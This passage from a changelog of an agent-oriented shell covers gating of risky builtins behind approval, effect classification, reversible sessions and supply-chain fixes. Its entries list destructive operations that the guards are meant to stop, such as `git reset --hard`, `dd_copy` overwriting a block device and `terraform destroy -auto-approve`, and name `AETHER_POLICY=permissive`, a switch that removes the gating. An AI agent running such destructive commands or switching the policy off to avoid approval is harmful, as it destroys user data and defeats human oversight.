    string and blanked the code after it. The violation count fell from 6 to 3
    and *looked like progress*; `platform_machine_id` had simply become
    invisible. Four canary tests now assert that known-acting code is still
    seen, because a blind lint reports zero and zero is indistinguishable from
    success.

### Notes

Two findings came from driving the real binary as an agent, and neither was
reachable by reading code:

- **A type is not a format.** `ls` declares `ext:str`, which is true, and
  `where(fn(f) => f.ext == "rs")` still matched nothing — the value is `".rs"`.
  The filter did not error; it returned an empty set, the worst failure mode
  available, because an empty result is a plausible answer.
- Argument shapes are still discovered by failing: `sort_by("size")` returns an
  actionable error, but only after the call is made.

## [7.2.0] - 2026-08-11

Debt paydown, measured at each step. Three of the items below were found by
checking a result rather than believing it, and two were live bugs rather than
debt.

### Fixed

- **The Python SDK could never have worked.** `AetherRuntime.eval` ran
  `ae -e <code> --json`. The binary takes `-c/--command` and has no `--json`, so
  clap rejected the call and *every* `eval()` raised `RuntimeError`. Fixed to
  `ae -c <code> --deterministic`, verified by calling it, and
  `tests/sdk_contract.rs` now runs the binary with the flags read out of the SDK
  source so they cannot drift apart again.

- **Handles and the journal were useless to SDK users.** Both were
  process-lifetime, but the SDK spawns a fresh process per call — so every
  handle id was unresolvable and every journal empty. `undo` would have reported
  `0 restored, complete: true`: succeeding at nothing, the exact failure the
  journal exists to prevent. Both are now persisted to a session directory keyed
  by workspace (`AETHER_SESSION`/`AETHER_SESSION_DIR` override), and proven by
  **spawning the real `ae` binary twice** — clearing a static would only show
  that the loader runs.

  Persistence uses serde's representation, not `Value::to_json`: the latter
  renders `Uri` as a bare string, so a round-trip returns `Str` and the
  losslessness guarantee would have been quietly broken. Checked before being
  relied on.

### Changed

- **The effect ratchet now follows delegation.** It read only `bi_*` bodies, so
  a builtin handing its side effect to `cloud_run_cmd`, `kubectl_text` or
  another builtin was invisible — 209 of them. Following calls two levels deep
  and reading helper bodies found **116 registered builtins acting while
  classified `Pure`**; all are now classified from what their helper actually
  runs, with a builtin that delegates to another inheriting its effect.

  | | before | after |
  |---|---|---|
  | classified | 485 | **601** |
  | fall through to `Pure` | 63% | **54%** |

  Getting a trustworthy number took three fixes to the lint itself. It indexed a
  `&str` by byte offset (the source contains `…`, so it panicked); it read
  `BTreeMap::new()` as a call to a free function named `new`; and — the one that
  mattered — it matched `fn` inside a **comment**, binding `// fn json_to_value(…)`
  to the next real function's body, `bi_rm`, which deletes files. That phantom
  replaced the genuine entry and the lint reported `json_parse` as a builtin
  that deletes files. Trusting the first count would have "fixed" it by
  misclassifying a pure function. `the_lint_does_not_read_comments_as_code`
  pins that case.

- **`WriteLocal` and `Network` are now audited centrally** in agent mode. They
  still decide `Allow` — but "allowed" and "unobserved" are different things,
  and these previously left no trace at all.

- **The workspace jail applies at the dispatcher**, for arguments that
  demonstrably *are* paths: a string that resolves to an existing file or
  directory is a path by observation, not by guesswork. Everything else
  (subcommands, container names, SQL) is left to the hand-written call sites.
  The asymmetry is deliberate — a missed jail check is a gap those call sites
  still cover, while a false one refuses a legitimate call with no workaround.

### Added

- **Polymorphic return shapes.** Refusing to describe `first`, `last`, `take`,
  `unique`, `reverse` and `values` left the most-used combinators undocumented,
  yet their shapes are not unknown — only *relative*. The notation gained one
  variable, `T`, bound to the first argument's element type, taking proven
  shapes from **11 to 17**.

  The proof inverts for these: a fixed shape is proven by probes **agreeing**, a
  relative one by probes **disagreeing exactly as `T` predicts**, with a test
  that `first` really does vary with its input — otherwise `T` would be a
  misleading way to say something fixed.

  `sum` stays undeclared. It yields `int` for integers and `float` for floats,
  which is a promotion rule rather than the element type, and `T` would be a
  plausible-looking lie. A test pins that decision so the table is not
  "completed" later.

## [7.1.0] - 2026-08-11

### Changed

- **Effect classification is now enforced, not merely advertised.**
  `effect_of` describes an operation's danger; `guard` is what acts on it. Only
  **51 of ~1,300** builtins ever reached `guard`, so 6.0.0's classification of
  306 process-spawning builtins improved what the ontology *told* an agent
  without changing what the shell would *let* one do. An agent that read
  `x-effect` and respected it was protected; an agent that simply called the
  tool was not — `git_clean` was labelled `Destructive` and still deleted
  untracked files unguarded.

  `safety::guard_dispatch` closes that at `call_with_input_inner`, the one place
  every builtin already passes through. Roughly 90 builtins in the `Process`,
  `Destructive` and `Exec` classes now meet the policy table, with an approval
  path and an audit entry where they previously had neither.

  Scoped deliberately:

  - `WriteLocal` and `Network` are **excluded**. Both already decide `Allow` in
    agent mode, so central guarding would double their audit and governor
    accounting without changing one decision.
  - The workspace **jail stays at hand-written call sites**, which know their
    real targets. A central point cannot tell which string arguments are paths,
    and jailing anything path-shaped would reject legitimate calls.
  - Read-only builtins stay ungated, so exploration is untaxed.

- **`safety::SELF_GUARDED`** lists the 52 builtins that enforce policy
  themselves, skipped centrally so one action is not admitted twice.
  `tests/guard_enforcement.rs` derives the same set from the source and fails on
  any disagreement, so the list cannot drift as call sites change.

### Fixed

- **`apply` was double-gated by the first cut of central enforcement.** It gates
  a whole plan on one plan-derived token, jails each operation and snapshots
  into a transaction — but it never calls `guard`, so a detector looking only
  for `guard(` omitted it. Guarding it generically as `Exec` demanded a second,
  unrelated token and returned before the code that hands back the plan token,
  turning a working approval flow into a dead end. Caught by
  `tests/transactions.rs`; the detector now reads for approval checks as well as
  guards, and a regression test names the case.

- **CI formatting.** 7.0.0's new modules and tests were never run through
  `cargo fmt`, so `cargo fmt --check` failed on master while the suite and
  clippy were green. The published crate was unaffected — the failure was
  cosmetic — but `fmt` is now part of the local gate rather than something only
  CI checked.

## [7.0.0] - 2026-08-11

Three features aimed at the agent *loop* rather than the individual call: how
many round-trips it takes to get a call right, how much of the world lands in
the context window, and what happens when a step was wrong.

### Added

- **Return shapes (`x-returns`).** The agent surface described inputs
  (`json_schema`) and danger (`x-effect`) but never the *result*, so an agent
  meeting one of ~1,300 unfamiliar builtins had to run it to learn the shape and
  only then write the pipeline it wanted. `crate::shapes` advertises the shape
  ahead of the call — `ls` is `array<record{ext:str,is_dir:bool,…}>` — which is
  enough to compose `ls(".") | where(fn(f) => f.is_dir) | select("name")`
  correctly the first time.

  **Only proven shapes are advertised.** Declaring a shape from a name is the
  reasoning that produced 28 misclassified effects and then 306 more, so
  `tests/return_shapes.rs` requires every entry to be reproduced by *calling*
  the builtin, and to agree across probes with **different input types**. That
  second rule immediately caught five builtins a single probe would have
  mis-declared: `values`, `first`, `unique` and `reverse` return whatever they
  were handed, and `sum` yields `int` or `float` depending on its operands. They
  are polymorphic, this notation cannot yet say so, and silence is the honest
  answer — so 11 shapes ship rather than 16 wrong ones.

- **Result handles.** A result too large to be worth sending whole now stays
  server-side and is rendered as a reference — id, shape, item count, a short
  preview, and the call that narrows it down. The agent composes against it
  (`handle("h1") | where(…) | take(5)`) and only the small answer crosses back.

  | rows | whole | handle | |
  |---|---|---|---|
  | 400 | 2,975 tokens | 113 tokens | **26.3×** |
  | 2,000 | 15,709 tokens | 115 tokens | **136.6×** |

  Real cl100k. The ratio grows with the payload because the summary is
  constant-size, so no single multiplier describes it — which is why both rows
  are given. This is the lever AECON's ~2× could not reach: the cheapest tokens
  are the ones never sent.

  The value is kept **whole**, not summarised: `handle(id)` returns exactly what
  was computed. The preview states how many items it omits, because a preview
  that reads like a complete result is how silent truncation misleads. An opaque
  blob (a single huge string) is deliberately *not* handled — a reference the
  agent cannot narrow down trades a cost for a dead end. `AETHER_HANDLE_BYTES=0`
  restores whole results.

- **Reversible sessions.** Before any `WriteLocal` or `Destructive` call, the
  prior contents of the files it might touch are captured; `undo(n)` puts them
  back, `journal()` shows what was recorded. This is hooked at
  `call_with_input_inner` — the one boundary every builtin passes through, and
  already the single boundary for error structuring — so it covers every builtin
  instead of ~300 call sites.

  The motivation is that 6.0.0 bought safety with friction: 166 builtins now
  stop and ask, and every approval is a round-trip. Reversibility buys the same
  safety more cheaply, because a write that can be undone need not be prevented.

  **`undo` reports what it could not reverse.** A network call cannot be
  unsent, a directory tree is not captured, an oversized file is not held — each
  is journalled as an explicit irreversible entry, and `complete: false` comes
  back whenever any remain. A partial undo that claims success is worse than no
  undo, since it converts a recoverable situation into one where the user
  believes they have already recovered; `tests/reversible_sessions.rs` asserts
  exactly that case.

  Agent-mode only, so the human REPL is unchanged and pays no I/O.
  `AETHER_JOURNAL=on|off` forces it either way.

### Changed

- **BREAKING (agent surface):** a result over `AETHER_HANDLE_BYTES` (default
  2,048 rendered bytes) is delivered as a handle rather than as data. Consumers
  that expected whole results for large payloads must either follow the handle
  or set `AETHER_HANDLE_BYTES=0`. Human output is untouched.

## [6.0.0] - 2026-08-11

### Changed

- **All 306 ratchet-listed builtins are now classified, and the baseline is empty.**
  5.2.0 shipped `tests/effect_ratchet.rs`, which found 306 builtins that construct an
  OS process while `safety::effect_of` returned `Pure` — meaning `guard()` and the
  agent-facing ontology both described them as side-effect-free. Each has been given
  an effect derived from the argv its body actually builds:

  | Effect | n | Examples |
  |---|---|---|
  | `ReadLocal` | 140 | `git_status`, `pkg_list`, `platform_cpu`, `hw_gpu` |
  | `Exec` | 73 | `pytest_run`, `cargo_run`, `db_sqlite_query`, `eslint_check` |
  | `WriteLocal` | 52 | `tar_extract`, `black_format`, `ssh_keygen`, `diag_fix` |
  | `Network` | 24 | `git_push`, `gh_pr`, `skopeo_copy`, `rustup_update` |
  | `Process` | 13 | `svc_start`, `gui_close_window`, `tmux_attach` |
  | `Destructive` | 4 | `git_clean`, `git_reset`, `session_rollback`, `dd_copy` |

  The tiering rule is recorded in `effect_of` so it can be applied to the next builtin:
  irrecoverable deletion → `Destructive`; contacts another host → `Network`; process or
  window lifecycle → `Process`; writes a file or rewrites source → `WriteLocal`; only
  reads *and* executes no caller- or project-supplied code → `ReadLocal`; anything else
  → `Exec`. An unclear argv resolves to `Exec`, never `ReadLocal` — a false "dangerous"
  costs one approval, a false "safe" cannot be taken back.

  **This changes agent-mode behaviour.** 166 builtins that previously ran unguarded now
  meet the policy table, and those classified `Destructive` require an approval token;
  `AETHER_POLICY=permissive` restores the old behaviour wholesale. The remaining 140 are
  the read-only wrappers an agent leans on while exploring, and keep zero friction.

  Three of these were not merely unclassified but actively dangerous while advertised as
  pure: `git_clean -d` deletes untracked files, `session_rollback` is `git reset --hard`,
  and `dd_copy` can overwrite a block device. Two more are worth knowing about:
  `db_sqlite_query` passes caller SQL to the `sqlite3` binary, so `query` is a name and
  not a constraint; and `diag_fix`/`refactor_remove_unused` run `cargo fix --allow-dirty`,
  rewriting sources with the safety net explicitly off.

  A first pass at sizing this split by *name* suffix predicted 72 read-only rather than
  the actual 140 — wrong by half, in the direction that would have produced needless
  approval prompts. The tiers above come from the argv, which is the same discipline
  the ratchet itself enforces.

## [5.2.0] - 2026-08-11

### Added

- **`@nest`: record-valued columns are expanded into dotted columns.** A nested cell
  previously serialized as whole JSON on *every row*, keys included — the exact cost
  this format exists to remove, and unreachable by any column pass. Expanding it into
  `meta.region` / `artifact.path` subjects each leaf to `@const`, `@dict`,
  `@prefix`/`@suffix` and `@same` like any other column. On a 30-row API-shaped
  payload: **583 → 258 tokens, a 2.26× reduction** (real cl100k, identical rows).

  Only records are expanded, so an array cell stays a single atom and the cell grammar
  stays flat. A top-level key is expanded only when nothing already occupies its dotted
  namespace, so a literal `user.id` column is never shadowed by a nested `user` record;
  an empty record is left whole rather than flattened to nothing; and a field that is
  not a record in every row is left alone.

- **Typed argument failures.** `bad_arg` already computed *expected* and *got* and then
  buried them in an English message. They are now structured fields on `SafetyError`,
  emitted as a pair in the error JSON and surfaced by `diagnose`, so an agent repairing
  an `E_BAD_ARG` does not have to parse prose to learn what shape was wanted.

- **An idempotency signal, distinct from error retryability.** `ErrorCode::retryable`
  describes the *error*; `Effect::retry_safe_by_class` and `safety::idempotent` describe
  the *operation*. A network timeout is a retryable error, but re-issuing the request
  behind it may duplicate the effect — an agent needs both facts, and conflating them is
  how duplicate side effects happen. Conservative by construction: only `Pure` and
  `ReadLocal` are safe by class and everything else opts in explicitly, because a false
  "unsafe" costs one stalled retry while a false "safe" cannot be taken back.

- **An effect ratchet that reads bodies, not names** (`tests/effect_ratchet.rs`).
  `effect_coverage.rs` audits names that advertise a side effect; this one flags any
  builtin whose body constructs a process, writes a file or opens a socket while
  `effect_of` returns `Pure`. Name-based reasoning is what produced the original
  misclassifications, so this checks the evidence instead.

  It found **306** such builtins — overwhelmingly wrappers around external developer
  tooling (`pytest_run`, `eslint_check`, `go_build`, `skopeo_copy`), an order of
  magnitude beyond the 28 the name lint caught. Reclassifying them is a behavioural
  change in agent mode and belongs to the maintainer, so this lands as a ratchet rather
  than a gate: `tests/effect_ratchet_baseline.txt` records the debt and **may only
  shrink**. A newly added builtin that acts while `Pure` fails the build — the mechanism
  that was missing while those 306 accumulated — and a baseline entry that no longer
  violates must be deleted rather than left to rot.

- **Cross-turn prefix stability is now measured** (`tests/prefix_stability.rs`), along
  with a test that a reordered result forfeits most of its prefix — which is what the
  determinism guarantee actually buys.

### Fixed

- **Non-scalar cells never round-tripped.** A `Record` or `Array` cell rendered as bare
  JSON via `aecon_atom`'s catch-all, and the decoder could not distinguish that from a
  string that merely looks like JSON — so every composite cell decoded back as `Str`.
  The format documented itself as "lossless and reversible"; for nested data it was not.
  A string opening with `{` or `[` is now JSON-quoted, reserving a bare `{`/`[` cell for
  a genuine composite, exactly as `""` already reserves the empty string. Found by
  round-trip tests written for `@nest`.

- **The prompt-cache figure was modelled, not measured.** The README gave *a 90%-stable
  prefix is ~4.1× cheaper over 20 turns*. Measured on a realistic 20-turn poll — 20 rows,
  one field changing per turn — it is **61.8% mean stability and 2.12× cheaper** at a 0.1
  cached-token rate. The gap is structural rather than a rounding error: a row that
  changes early truncates every byte after it, so stability depends on *where* the change
  lands, not only how much changed. Corrected to the measured figure with its method.

## [5.1.0] - 2026-08-10

### Added

- **Two more AECON factoring passes.** `@suffix` factors a shared *trailing* run
  out of a string column — file extensions, domain tails, id suffixes — the
  mirror of the existing `@prefix`, and composes with it on the same column. The
  suffix is searched in the residue the prefix leaves, so the two runs can never
  overlap, even on a value they consume entirely. `@same` elides a cell identical
  to the one above it in run-structured columns: an empty cell is an unambiguous
  sentinel because a genuinely empty string renders JSON-quoted (`""`).
  `@const` already covered columns constant across *every* row; `@same` covers the
  runs `@const` cannot see, which is the shape of any sorted or grouped result.

  Both are reversed by `aecon_decode` — the load-bearing test for each is the
  exact round-trip.

- **Per-column encoding is now chosen by exact character cost.** Raw, `@dict` and
  `@prefix`/`@suffix` are each costed as they will actually be emitted — including
  the `@same` elision that runs afterwards — and the cheapest wins. This replaces
  two hand-tuned dictionary heuristics (`d <= rows/2`, `avg_len >= 3`) that
  mis-fired in both directions: they declined dictionaries that would have paid on
  long values, and, because `@dict` was tried first and won by default, they took
  columns that prefix/suffix factoring would have compressed much harder. A table
  with nothing to factor now emits no metadata lines at all.

  Together the three changes take a 30-row grouped listing with paths from **265
  to 153 tokens — 42% fewer** (real cl100k, identical rows, encoder before vs.
  after).

### Fixed

- **A tab inside a value silently corrupted its own dictionary.** `@dict` emits its
  distinct values tab-separated but accepted any `Value::Str`, so a value containing
  a tab split into two dictionary entries and every row referencing it decoded to
  the wrong string — `"a\tbcd"` came back as `"a"`. Lossy, silent, and reachable
  from ordinary data. Dictionary eligibility is now bare-safe strings only, matching
  what `@prefix`/`@suffix` already required.

- **A row factored away to nothing was silently dropped.** A single-column table
  whose value was entirely consumed by `@prefix` rendered as a bare empty line,
  and the decoder skipped every empty line — losing the row with no error. This
  predates `@suffix` (`@prefix` alone reproduces it) and was found by a
  round-trip test written for the new pass. Trailing blank lines are still
  treated as formatting; interior ones are now read as rows.

- **The release verifiers checked the wrong thing.** Added on 2026-08-07 to stop
  `continue-on-error` from masking failed publishes, they asked the registry
  whether the version was present — which proves the *state*, not that the run
  did anything. The v5.0.0 release showed why that is not enough. The crates.io
  job's log reads:

  ```
  CARGO_REGISTRY_TOKEN:
  error: crate aethershell@5.0.0 already exists on crates.io index
  ##[error]Process completed with exit code 101
  ```

  …and the verifier then printed `✅ 5.0.0 is published` — true, but only because
  a maintainer had published it by hand minutes earlier. So the step reported
  green over a publish that had exited 101: the exact failure mode it was written
  to catch, reproduced one level up.

  All three verifiers (crates.io, npm, PyPI) now capture the publish step's `id`
  and report two facts separately — *did this run publish* and *is it on the
  registry* — failing the job when the first is `false`. `continue-on-error` stays
  so the rest of the release proceeds, but the outcome is no longer rewritten to
  success.

- **Confirmed fixed:** the `draft: false` change from 4.1.0 works. v5.0.0 produced
  exactly one published release with 9 assets and release notes, and there are now
  **0 orphan drafts** (18 had accumulated between v0.3.0 and v4.0.0).

## [5.0.0] - 2026-08-10

Major version because agent-mode behaviour changes in ways that will break
existing callers. See **Breaking changes** below before upgrading.

### Breaking changes

1. **Nine builtins now require approval in agent mode.** `ssh_exec`,
   `docker_exec`, `podman_exec`, `k8s_exec`, `tool_exec`, `rlm_spawn`,
   `terraform_destroy`, `cloud_instance_destroy` and `db_sqlite_drop_table` were
   ungated; they now refuse with `E_NEEDS_APPROVAL` unless approved. An agent-mode
   script calling any of them will fail where it previously ran. Grant a
   session-scoped RBAC permission, approve per-call with `approve(token)`, or run
   outside agent mode. **Human mode is unchanged.**

2. **`remote_exec` and `cloud_deploy` no longer claim success they never had.**
   `remote_exec` returned `status: "executed"` and `cloud_deploy` returned
   `status: "deployed"`; both are stubs that perform no action. They now return
   `status: "simulated"` with `simulated: true`. Code branching on the old strings
   was branching on a fiction, but it will still need updating.

3. **Every builtin failure is now a structured error.** Failures that previously
   surfaced as bare prose now carry a stable code (`E_UNKNOWN` at minimum). In
   agent mode an uncaught error renders as JSON rather than a sentence. Callers
   matching on error *text* should match on `error.code` instead.

4. **`effect_of` reclassified 61 builtins** away from `Pure`, including the whole
   `web_*` family and every package installer. Anything consuming `x-effect` from
   the ontology, or the effect class via the MCP tool specs, will see different
   values — accurate ones, but different.

### Added — self-healing (agentic-first §9, §11)

The design claimed a self-correcting loop *"falls out of"* structured errors.
It does not fall out; the inference holds only if failures actually carry codes,
suggestions are real, repair context is cheap, and a failed attempt leaves no
debris. Each of those is now built and asserted rather than assumed.

- **Every builtin failure now carries a stable code.** `builtins::call_with_input`
  routes all errors through `safety::ensure_structured`: an error with a specific
  code passes through untouched, anything else becomes `E_UNKNOWN` with its
  original message preserved verbatim and `retryable: false`. Previously ~879
  `anyhow!`/`bail!` sites in `builtins.rs` reached the agent as prose with nothing
  to branch on, against ~520 sites using the structured helpers. New codes:
  `E_UNKNOWN_BUILTIN`, `E_UNKNOWN`; `ErrorCode::retryable()` is now the single
  definition of which failures a repair loop should act on.

- **The same boundary fills in a missing `builtin` name.** `safety::arg_err` takes
  only a message, so its `builtin` field was empty at ~490 call sites — meaning
  `diagnose` could not look up a signature for the majority of `E_BAD_ARG`
  failures, the exact population it serves. The call site is the one place that
  knows the name, so it is filled there rather than at hundreds of sites.

- **`did_you_mean` on `E_UNKNOWN_BUILTIN`** — up to three nearest real names from
  a bounded Levenshtein scan of the live `BUILTIN_LOOKUP` table, ordered
  deterministically, **omitted entirely when nothing is close**. Replaces a
  suggester that searched a hardcoded list of 16 names out of 1,100+ and fell back
  to `"ls, cat, grep"` — a confident wrong answer, which costs a retrying agent a
  full round trip to learn nothing.

- **`diagnose(error)`** (dispatch 1139) — the minimal repair context for a failed
  call: code, `retryable`, hint, suggestions, and the offending builtin's signature
  and effect class. Never costs more than a full `ontology_describe`, and about
  half on richly-documented builtins (map 82 vs 206 tokens, http_get 91 vs 170;
  thin definitions like grep 54 vs 67 save little, which is the honest shape of a
  disclosure win). Named `diagnose` because `explain` was already taken.

- **`try_repair(code)`** (dispatch 1140) — does not invent a fix; makes retrying
  *safe*. Brackets evaluation in a unique named savepoint and rolls back to it on
  failure, so attempt N+1 starts from the state attempt N did rather than from a
  half-applied batch. Returns the structured error alongside `restored`, and leaves
  an enclosing transaction's earlier work intact.

- **`agentic_eval::repair`** — a reusable harness that measures repair rate by
  *replaying* the corrected call, and scores a `MisleadingError` (stable code,
  confident hint, suggestion that does not work) distinctly from an honest dead
  end. An error can look actionable at every structural layer and still send the
  agent the wrong way; only re-running separates the two.

- **§11's self-correction metric is filled in.** It read `≥X%` for as long as the
  document existed. Measured (`tests/repair_rate.rs`): **8/8 (100%)** of plausible
  misspellings repaired by a model-free strategy, **0 uncoded failures** across a
  13-case mixed corpus including real runtime failures. The figure is a floor (no
  model involved) and deliberately scoped — wrong-argument failures are
  diagnosable but not mechanically repairable, and a test pins that down so the
  headline cannot be read as "all failures are repairable".

- **`did_you_mean` now covers module functions too.** `file.read`/`str.upper`
  resolve as *record fields*, not through `BUILTIN_LOOKUP` — and a dotted module
  path is what a model actually writes. `file.raed(…)` previously dead-ended on
  the prose "field 'raed' not found in record": no code, no candidates. It is now
  `E_UNKNOWN_FIELD` with `did_you_mean: ["read"]`, suggested from the record's own
  keys, which also covers ordinary record typos.

Full workspace suite green: 90 suites, 1770 tests, 0 failures.

### Security

- **28 builtins that name a side effect were classified `Effect::Pure`.** §12 of
  the agentic-first design listed effect-tagging 1,100+ builtins as unfinished
  labour and proposed a lint; the lint now exists (`tests/effect_coverage.rs`) and
  found the risk was not hypothetical. Among the 28: `ssh_exec`, `sudo_exec`,
  `remote_exec`, `docker_exec`, `k8s_exec`, `kubectl_exec`, `kubectl_delete`,
  `terraform_destroy`, `cloud_instance_destroy`, `db_sqlite_drop_table`. Because
  `Pure` is the fall-through class, each was advertised to agents as
  side-effect-free through the ontology's `x-effect` annotation, and would have
  been allowed outright by `guard()`. All 28 are now classified; 2 were genuine
  false positives (`platform_has_sudo` is a `which` lookup, `platform_shell_type`
  an env read) and are allow-listed with that reason recorded.

- **Those builtins are now actually gated, not just re-labelled.** A tag only
  changes what is advertised; `guard()` must be called at the site for anything to
  be enforced. Guards were wired into the eight that genuinely act — `ssh_exec`,
  `docker_exec`, `podman_exec`, `k8s_exec`, `tool_exec`, `rlm_spawn`,
  `terraform_destroy`, `cloud_instance_destroy`, `db_sqlite_drop_table` — so in
  agent mode they now refuse with `E_NEEDS_APPROVAL` and are written to the audit
  log. `terraform destroy -auto-approve` is the sharpest case: it does not prompt
  on its own, so approval either happens at the guard or nowhere. **Human mode is
  unchanged.** `kubectl_delete`/`kubectl_exec` needed nothing — they are aliases of
  the already-guarded `k8s_*`.

  **Reading each body before wiring a guard corrected four of the lint's own
  results.** `sudo_exec` returns "use sudo directly in terminal"; `watchexec_run`
  returns a suggested invocation; `env_shell` reads `$SHELL`; `remote_exec` is a
  stub whose own comment says *"Simulate remote execution"*. All execute nothing,
  and all had been tagged `Exec` **from the name alone** — the exact error the lint
  exists to catch, committed while fixing it. A name-based lint nominates suspects;
  it does not convict. Each acquittal is allow-listed with its verified reason.

  **What this still does not fix:** **1,183 of 1,301 builtins (91%) fall through to
  `Pure`**, and the lint only sees names that advertise a side effect — a dangerous
  builtin with an innocuous name remains invisible to it. `db_sqlite_exec` is
  classified `Exec` but deliberately left unguarded, since gating it would put
  every sqlite *read* (including `db_kv_get`) behind approval. Flipping the default
  to a restrictive class would gate ~1,000 builtins at once: a product decision.

- **Package installers were classified `Pure`.** Broadening the lint past
  exec/delete names to egress and persistence surfaced 29 more, including
  `npm_install`, `yarn_install`, `pnpm_install`, `bun_install`, `pipx_install`,
  `poetry_install`, `pkg_install`, `asdf_install`, `helm_install`,
  `marketplace_install` and `pre_commit_install` — each shells out to a package
  manager that fetches remote code and runs its install scripts. That is the
  supply-chain surface (CWE-494), and `effect_of` was reporting
  `npm_install("anything")` as side-effect-free. Now `Exec`;
  `helm_uninstall`/`marketplace_uninstall` are `Destructive`.

- **The `web_*` family was gated at runtime but advertised as `Pure`.** Every
  `web_*` fetch already routes through `guard_network` with `Effect::Network`, but
  `effect_of("web_post")` returned `Pure` because the Network arm only matched
  `http*`/`net_`/`nc_`. The control was correct; the label an agent reads was not.
  They now agree. Also classified: `scp_upload`/`scp_download`/`wget_download`/
  `marketplace_publish` as `Network`, and `write_file`/`write_json`/`text_write`/
  `save_json`/`gui_dialog_file_save`/`fs_mount` as `WriteLocal`.

- **A third lint pass** added privilege/service-control names
  (`chmod`/`chown`/`restart`/`deploy`/`service`) and classified the eight it
  surfaced: `svc_restart` and `k8s_rollout_restart` as `Process` (restarting a
  service interrupts whatever it was doing), `chmod`/`fs_chmod`/`fs_chown` as
  `WriteLocal`, and `k8s_deployments`/`k8s_services` as `Network` — they are reads,
  but *remote* ones that ship credentials to a cluster endpoint.

  Effect coverage after three passes: **1,122 of 1,301 (86%) fall through to
  `Pure`**, down from 1,183; classified builtins 118 → 179.

### Fixed

- **`remote_exec` claimed to have executed commands it never ran.** It returned
  `status: "executed"` from a stub whose own comment reads *"Simulate remote
  execution (in real impl would use SSH/RPC)"*. An agent acting on that would
  believe a service was restarted or a deploy done. It now reports
  `status: "simulated"` with an explicit `simulated: true` and an output string
  saying the command was not run.

- **`cloud_deploy` fabricated deployments the same way.** It minted a UUID and
  returned `status: "deployed"` with a timestamp, while containing no HTTP client
  and spawning no process — it contacts no cloud provider at all. Found by the
  third lint pass. Now `status: "simulated"` with `simulated: true` and a `note`
  saying no deployment was created.

  **The documentation was worse than the code.** `docs/book/src/advanced/distributed.md`
  showed `remote_exec` returning a real result (`# 15`), and the rolling-deploy
  runbook in `docs/book/src/examples/devops.md` used it to
  `systemctl restart aethershell` on every node — a deploy in which every node
  reports success without ever being restarted. The runbook now uses `ssh_exec`,
  which really executes and is approval-gated in agent mode.
- **`aethershell` is now registered on PyPI, closing finding 12.** The SDK is
  published as `aethershell` 1.5.0 and `pip install aethershell` works —
  verified in a clean virtualenv, not from the upload's own success message.
  The name can no longer be claimed by a third party, which was the actual
  vulnerability: the docs told users to install it, `pip install` executes
  package code, and nobody owned the name.

  The sdist was scanned before upload (21 files, no username, host paths or
  credential-shaped strings) because PyPI releases can be yanked but never
  deleted. That inspection also caught something the source tree did not show:
  the SDK `README.md` is the package's PyPI long description, and it still
  carried the "**do not run `pip install aethershell`**" warning added earlier
  the same day. Publishing then would have made that warning the package's
  front page.

- **Correction: `CARGO_REGISTRY_TOKEN` was never set on this repository
  either.** A comment in `release.yml` claimed the crates.io publish step
  "demonstrably works — crates.io has the published versions". Wrong reasoning:
  the repository has *no* Actions secrets at all, the v4.1.0 run shows
  `CARGO_REGISTRY_TOKEN:` empty, and those versions exist because they were
  published manually from a local token. All three publish jobs have always
  failed, for three unrelated reasons, and the suppression made every one look
  like success. Corrected in place.

### Changed
- Python SDK install instructions point at PyPI again, and note that the SDK
  versions independently of the shell (SDK 1.5.0 against shell 4.1.0).

## [4.1.0] - 2026-08-07

### Security
- **The Agent API's deadline now reaches the interpreter, so evaluation stops
  itself.** 4.0.0's request deadline freed the connection and the async worker
  but could not stop the work: dropping a `spawn_blocking` handle does not
  cancel the closure, so a wedged evaluation kept a blocking-pool thread until
  it returned on its own. `safety::enter_deadline` sets a per-thread limit that
  `eval_expr` checks.

  Three details carry it. The language has **no loop constructs** — unbounded
  work is recursion or large data, both of which pass through `eval_expr`, so
  one check covers it (worth confirming: a check placed in a loop evaluator
  would have covered nothing). The clock is **sampled every 1024 steps** rather
  than read per AST node, so with no deadline set — the REPL, scripts, every
  test — the check is one thread-local read. And the guard **restores rather
  than clears**, because these threads are pooled: a deadline left set would
  make the next request on that thread fail instantly, a worse bug than the one
  being fixed. Both properties are tested.

  **Still not bounded:** a builtin already blocked in a syscall — `sleep 3600`,
  a subprocess wait, a network read — never returns to the interpreter to be
  asked. The gap is narrower, not gone.

  **Verified by disabling it.** The test asserts a long evaluation stops near
  its deadline; with `check_deadline()` commented out it hung until killed at
  400 s, against 26 s passing. Three changes in this cycle reviewed as correct
  and did nothing, so a passing test is not evidence until its failing form has
  been seen.

- **Recursion no longer aborts the process, and usable depth went from ~35 to
  1900+ (CWE-674).** `let f = fn(x) => f(x)` overflowed the stack and killed the
  process. The new evaluation deadline could not catch it, because a stack
  overflow does not unwind.

  A depth counter alone would not have fixed it: low enough to fire before the
  stack does (~25) rejects ordinary recursive programs, high enough to be usable
  never fires. So the stack came first. `safety::with_eval_stack` runs
  evaluation on a 256 MB stack (reserved address space, not committed memory, so
  it costs nothing until used) and `main` is a thin wrapper around it. The Agent
  API's tokio runtime sets `thread_stack_size` to match — easy to miss and
  necessary, because evaluation there happens on tokio's own `spawn_blocking`
  workers, which would otherwise keep the default stack regardless of what
  `main` does. `safety::MAX_CALL_DEPTH` (2000) is then enforced through an RAII
  guard, so depth unwinds even when an inner call returns `Err`.

  Measured, debug profile, same machine:

  | Depth | Before | After |
  | --- | --- | --- |
  | 40 | **stack overflow** | ok |
  | 1900 | stack overflow | ok |
  | 2100 | stack overflow | **refused cleanly** |
  | unbounded | **process abort** | **refused cleanly** |

  Two wrong turns worth recording. The guard went first into
  `builtins::call_lambda`, which is not on this path — `eval.rs` has four more
  entry points, and with only the first guarded `f(2500)` still returned a
  result. It looked correct and did nothing. Then the test asserting deep
  recursion overflowed anyway, because a default test thread has ~2 MB while the
  limit needs ~60 MB to be reachable: the stack beat the limit, which is the
  exact failure the large stack exists to prevent.

  **Constraint on the fix:** the depth limit is only safe with the large stack.
  An embedder calling `eval::eval_program` on an ordinary thread gets the limit
  but not the stack, so deep recursion still aborts first. Use
  `safety::with_eval_stack` or set an equivalent `stack_size`.

- **Docs no longer direct users to an unclaimed package name (CWE-494).**
  `docs/api/PYTHON_SDK.md`, the book, and the SDK README all told readers to run
  `pip install aethershell`. That package **is not on PyPI, and the name is
  unregistered** — so the command installs whatever a third party has uploaded
  under it, and `pip install` executes package code at install time. The
  project's own documentation was the delivery mechanism.

  Found by checking whether a thing the build *claims* to do actually happened,
  rather than by reading the workflow. The giveaway was version drift — the
  crate is at 4.0.0 while `integrations/python/pyproject.toml` says 1.5.0 and
